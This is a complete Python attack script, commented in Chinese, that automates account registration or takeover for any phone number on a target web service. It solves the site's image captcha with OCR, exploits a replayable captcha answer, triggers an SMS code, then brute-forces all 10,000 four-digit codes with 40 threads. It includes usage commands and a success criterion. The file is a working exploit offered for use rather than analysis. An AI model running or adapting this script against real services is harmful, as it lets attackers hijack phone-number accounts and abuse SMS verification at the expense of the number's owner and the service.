#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
4 位短信验证码爆破注册 —— 配合「图形码答案可重放」完成任意手机号注册/接管。

链路：
  GET  /api/Exhibitionhall/otherCaptchaByRedis?phone=&rand_id=   -> 4 位纯色数字图 + rand_id
  POST /api/v1/sendsms  {mobile,type=register,sms_verification_code,rand_id} -> 下发短信码
  POST /api/v1/register {mobile,smscode=NNNN,password,invitation_code}       -> 注册成功 + token
  POST /api/v1/login    {mobile,password}                                    -> 登录成功 + token

前提：
  1) 目标可达，注册/发码面匿名可访问；
  2) 能离线识别图形码（ddddocr；纯 PIL 方案见同库 sms-4digit-solidcolor-captcha-ocr-...）；
  3) 图形码答案不消费且不与手机号绑定（同库 sms-captcha-answer-not-consumed-client-rand-id-default-1234）；
  4) 目标手机号未注册。

用法：
  # 全自动：自己取码、识别、发码、爆破
  python3 sms_register_brute.py https://<HOST> <MOBILE> Abc12345
  # 已手动拿到 rid/答案：跳过取码发码，直接爆破
  python3 sms_register_brute.py https://<HOST> <MOBILE> Abc12345 \
      --rid iry4bf --ans 2580 --start 0 --end 10000 --workers 40

判据：响应里不再出现「验证码错误」即为命中（其它分支一并打印原文）。
注意：本机有代理时务必直连（trust_env=False + proxies 置空 / curl --noproxy '*'）。
"""
import argparse
import base64
import concurrent.futures
import json
import random
import string
import threading
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0 Safari/537.36")

_local = threading.local()
_ocr_obj = None


def sess():
    """线程本地 Session，禁掉环境代理，避免代理按 Host 分流造成假阴性。"""
    s = getattr(_local, "s", None)
    if s is None:
        s = requests.Session()
        s.trust_env = False
        _local.s = s
    return s


def post(base, path, data, timeout=10):
    return sess().post(base.rstrip("/") + path, data=data,
                       headers={"User-Agent": UA}, timeout=timeout,
                       proxies={"http": None, "https": None})


def get_captcha(base, mobile):
    rid = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
    r = sess().get(base.rstrip("/") + "/api/Exhibitionhall/otherCaptchaByRedis",
                   params={"phone": mobile, "rand_id": rid},
                   headers={"User-Agent": UA}, timeout=10,
                   proxies={"http": None, "https": None})
    j = r.json()
    png = base64.b64decode(j["data"]["image"].split(",", 1)[1])
    return j["data"]["rand_id"], png


def ocr(png):
    """4 位纯色数字图离线识别；长度不对就抛异常让调用方重取。"""
    global _ocr_obj
    if _ocr_obj is None:
        import ddddocr
        _ocr_obj = ddddocr.DdddOcr(show_ad=False)
    txt = _ocr_obj.classification(png)
    digits = "".join(ch for ch in txt if ch.isdigit())
    if len(digits) != 4:
        raise ValueError("ocr failed: %r" % txt)
    return digits


def send_sms(base, mobile, ans, rid, typ="register"):
    r = post(base, "/api/v1/sendsms",
             {"mobile": mobile, "type": typ,
              "sms_verification_code": ans, "rand_id": rid})
    return r.status_code, r.text


def brute(base, mobile, password, start, end, workers):
    found = threading.Event()
    lock = threading.Lock()
    stats = {"code_err": 0, "other": 0, "net_err": 0}
    odd = []
    t0 = time.time()

    def one(i):
        if found.is_set():
            return None
        code = "%04d" % i
        try:
            r = post(base, "/api/v1/register",
                     {"mobile": mobile, "smscode": code,
                      "password": password, "invitation_code": ""})
            t = r.text
            hit = "验证码错误" not in t
            with lock:
                if hit:
                    stats["other"] += 1
                    odd.append((i, code, r.status_code, t[:300]))
                else:
                    stats["code_err"] += 1
            if hit:
                found.set()
                return (i, code, r.status_code, t[:500])
            return None
        except Exception:
            with lock:
                stats["net_err"] += 1
            return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(one, i) for i in range(start, end)]
        for f in concurrent.futures.as_completed(futs):
            r = f.result()
            if r:
                print("HIT/ODD", r, flush=True)
                if found.is_set():
                    break

    dt = time.time() - t0
    total = end - start
    print(json.dumps({"mobile": mobile, "range": [start, end], "workers": workers,
                      "seconds": round(dt, 1), "rps": round(total / dt, 1),
                      "stats": stats, "odd": odd[:5]}, ensure_ascii=False))
    return odd


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="https://<HOST>")
    ap.add_argument("mobile", help="11 位手机号")
    ap.add_argument("password", nargs="?", default="Abc12345", help="注册后设置的口令")
    ap.add_argument("--rid", default=None, help="已解图形码的 rand_id")
    ap.add_argument("--ans", default=None, help="已解图形码答案")
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--end", type=int, default=10000)
    ap.add_argument("--workers", type=int, default=40)
    a = ap.parse_args()

    rid, ans = a.rid, a.ans
    if not rid or not ans:
        for _ in range(10):
            try:
                rid, png = get_captcha(a.base, a.mobile)
                ans = ocr(png)
                break
            except Exception as e:
                print("[cap] retry:", e, flush=True)
                time.sleep(0.3)
        else:
            raise SystemExit("captcha unsolved")

    print("[cap] rid=%s ans=%s" % (rid, ans), flush=True)
    st, txt = send_sms(a.base, a.mobile, ans, rid)
    print("[sms] http=%s resp=%s" % (st, txt[:300]), flush=True)
    if "图形验证码错误" in txt or "已失效" in txt:
        raise SystemExit("captcha rejected; re-fetch and retry")

    brute(a.base, a.mobile, a.password, a.start, a.end, a.workers)


if __name__ == "__main__":
    main()
